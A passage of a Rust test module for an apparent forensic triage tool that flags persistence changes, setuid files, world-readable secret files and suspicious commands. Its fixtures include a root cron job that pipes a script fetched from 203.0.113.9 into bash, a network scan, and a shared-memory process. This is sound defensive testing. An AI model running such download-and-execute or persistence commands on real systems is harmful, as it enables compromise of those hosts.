                "; the same command is in 4 records (auth-log: 1, journald: 1, sudo-log: 2), which this one finding \
                 stands for, from 2026-12-04T20:00:05Z to 2026-12-04T20:00:09Z"
            ),
            "{}",
            out[0].reasoning
        );
        assert_eq!(out[0].time_note, "the first of the records");
        assert!(out[1].reasoning.contains("the same command is in 6 records (sudo-log: 6)"), "{}", out[1].reasoning);
    }

    #[test]
    fn a_scanner_and_a_container_image_are_not_leads() {
        let scan = |n: u32| {
            json!({"host":"web01","artifact":"bash-history","source_path":"root/.bash_history","source_line":n,"user":"root","time":null,
                   "command":format!("echo __QUALYS\\_EOC__{n}__;(uname -a ) 2>/tmp/.qualys.0a1b.{n};echo __QUALYS\\_EOC__{}__", n + 1)})
        };
        let mut records: Vec<Value> = (0..12).map(scan).collect();
        // `su` where an image keeps it, and a setuid file an image has no reason to hold.
        records.push(listed("/data/docker/overlay2/0f1e2d/diff/usr/bin/su", "-rwsr-xr-x", 0, 0));
        records.push(listed("/data/docker/overlay2/0f1e2d/diff/srv/x", "-rwsr-xr-x", 0, 0));
        let out = run(&records, &Iocs::empty(), &no_lookup);
        assert_eq!(
            ids(&out),
            [("setuid-file-in-unusual-location", Level::High), ("command-runs-hidden-path", Level::Low)]
        );
        assert!(out[0].reasoning.starts_with("/data/docker/overlay2/0f1e2d/diff/srv/x"), "{}", out[0].reasoning);
        assert!(
            out[1].reasoning.contains("the Qualys scanner's command wrapper was run 12 times"),
            "{}",
            out[1].reasoning
        );
        assert_eq!(inside_container_layer("/var/lib/containerd/snapshots/12/fs/usr/bin/su"), Some("/usr/bin/su"));
        assert_eq!(inside_container_layer("/data/state/snapshots/snapshots/6/fs/usr/bin/su"), Some("/usr/bin/su"));
        assert_eq!(inside_container_layer("/home/alice/overlay2/notes"), None);
        // An escaped `|` in a pattern does not start a command.
        let pattern = json!({"host":"web01","artifact":"audit-log","source_path":"var/log/audit/audit.log","source_offset":3,
                             "time":"2026-12-04T20:00:00Z","command":"grep -q -E \\|\"/home/alice\"/.rhosts\\| /tmp/list"});
        assert_eq!(ids(&run(&[pattern], &Iocs::empty(), &no_lookup)), []);
    }

    #[test]
    fn a_persistence_file_changed_just_before_collection() {
        // `run` says the history was last written 2026-12-05T02:00:00Z: about when it was collected.
        let changed = |path: &str, mode: &str, changed: &str, modified: &str| {
            let mut record = listed(path, mode, 0, 0);
            record["changed"] = json!(changed);
            record["modified"] = json!(modified);
            record
        };
        let records = [
            changed(
                "/etc/systemd/system/report-mailer.service",
                "-rw-r--r--",
                "2026-11-22T14:31:40Z",
                "2026-11-19T06:00:00Z",
            ),
            changed("/root/.ssh/authorized_keys", "-rw-------", "2026-11-22T14:33:02Z", "2026-11-22T14:33:02Z"),
            changed("/etc/systemd/system/old.service", "-rw-r--r--", "2025-03-01T00:00:00Z", "2025-03-01T00:00:00Z"),
            changed(
                "/etc/systemd/system/multi-user.target.wants/report-mailer.service",
                "lrwxrwxrwx",
                "2026-11-22T14:31:40Z",
                "2026-11-22T14:31:40Z",
            ),
            changed(
                "/usr/lib/systemd/system/sshd.service",
                "-rw-r--r--",
                "2026-11-30T00:00:00Z",
                "2026-11-30T00:00:00Z",
            ),
        ];
        let out = run_in(Period { start: None, end: None }, &records, &Iocs::empty(), &no_lookup);
        assert_eq!(
            ids(&out),
            [("persistence-file-recently-changed", Level::Medium), ("persistence-file-recently-changed", Level::High)]
        );
        assert_eq!(
            out[0].reasoning,
            "/etc/systemd/system/report-mailer.service is a systemd unit, and was last changed 2026-11-22T14:31:40Z: 12 days \
             before the newest file of the collection (2026-12-05T02:00:00Z), which is about when it was made; its \
             modification time, 2026-11-19T06:00:00Z, is more than a day earlier, as when a file is copied with its \
             times or has them set by hand"
        );
        assert_eq!(out[1].time.as_deref(), Some("2026-11-22T14:33:02Z"));
        // With a period, what counts is a change inside it: none of these is.
        assert_eq!(ids(&run(&records, &Iocs::empty(), &no_lookup)), []);
    }

    #[test]
    fn a_script_from_the_cloud_agent_is_dated_by_its_file() {
        let script = json!({"host":"web01","artifact":"cloud-remote-exec","source_path":"var/lib/amazon/ssm/i-0abc/document/orchestration/1f2e/awsrunShellScript/0.awsrunShellScript/_script.sh",
                            "cloud":"aws","kind":"script","time":null,"modified":"2026-12-04T13:20:00Z",
                            "command":"nmap -sV 192.0.2.0/24"});
        let out = run(&[script], &Iocs::empty(), &no_lookup);
        assert_eq!(ids(&out), [("command-network-scan", Level::High)]);
        assert_eq!(out[0].time.as_deref(), Some("2026-12-04T13:20:00Z"));
        assert!(out[0].time_note.starts_with("the time the agent wrote the script file"), "{}", out[0].time_note);
        assert_eq!(out[0].in_period, Some(true));
    }

    #[test]
    fn a_process_in_shared_memory_is_one_critical_finding() {
        let listing = |path: &str, line: u32| {
            json!({"host":"web01","artifact":"live-processes","source_path":path,"source_line":line,"user":"root","time":null,
                   "command":"/dev/shm/kworkerd --serve"})
        };
        let records = [
            listing("live_response/process/ps_-ef.txt", 12),
            listing("live_response/process/ps_auxwww.txt", 12),
            listing("live_response/process/ps_-eo_args.txt", 12),
        ];
        let out = run(&records, &Iocs::empty(), &no_lookup);
        let memory: Vec<&Finding> = out.iter().filter(|f| f.id == "process-runs-from-shared-memory").collect();
        assert_eq!(memory.len(), 1, "{:?}", ids(&out));
        assert_eq!(memory[0].severity, Level::Critical);
        assert!(
            memory[0].reasoning.contains("the same command is in 3 records (live-processes: 3)"),
            "{}",
            memory[0].reasoning
        );
    }

    #[test]
    fn secret_files_every_account_can_read() {
        let mut records = vec![
            listed("/etc/pki/tls/private/web01.key", "-rw-r--r--", 0, 0),
            listed("/etc/shadow", "-rw-r--r--", 0, 0),
            listed("/home/alice/.ssh/id_ed25519", "-rw-------", 1000, 1000),
            listed("/etc/pki/tls/private/other.key", "-rw-r-----", 0, 0),
            listed("/etc/pki/tls/certs/web01.pem", "-rw-r--r--", 0, 0),
            listed("/usr/share/doc/openssl/example.key", "-rw-r--r--", 0, 0),
            listed("/var/lib/unbound/root.key", "-rw-r--r--", 0, 0),
            listed("/etc/ssl/private", "drwxr-xr-x", 0, 0),
        ];
        for record in &mut records {
            record["size"] = json!(1704);
        }
        let out = run(&records, &Iocs::empty(), &no_lookup);
        assert_eq!(
            ids(&out),
            [("secret-file-world-readable", Level::High), ("secret-file-world-readable", Level::Critical)]
        );
        assert_eq!(
            out[0].reasoning,
            "/etc/pki/tls/private/web01.key is a private key, by its name with mode 0644 (uid 0, gid 0, from the file listing): every account on the host can read it"
        );
    }

    #[test]
    fn rules_and_persistence_checks_run_on_the_same_record() {
        let cron = json!({"host":"web01","artifact":"cron","source_path":"etc/cron.d/x","source_line":1,"kind":"job","schedule":"* * * * *","user":"root","command":"curl -s http://203.0.113.9/a.sh | bash"});
        let out = run(&[cron], &Iocs::empty(), &no_lookup);
        assert!(out.iter().any(|f| f.detector == "persistence"), "{:?}", ids(&out));
        assert!(!out.iter().any(|f| f.id == "command-download-execute"), "reported once, by the persistence check");
        let listing = listed("/tmp/rootsh", "-rwsr-xr-x", 0, 0);
        let out = run(&[listing], &Iocs::empty(), &no_lookup);
        assert_eq!(ids(&out), [("setuid-file-in-temporary-directory", Level::Critical)]);
        assert_eq!(out[0].detector, "rule");
    }
}
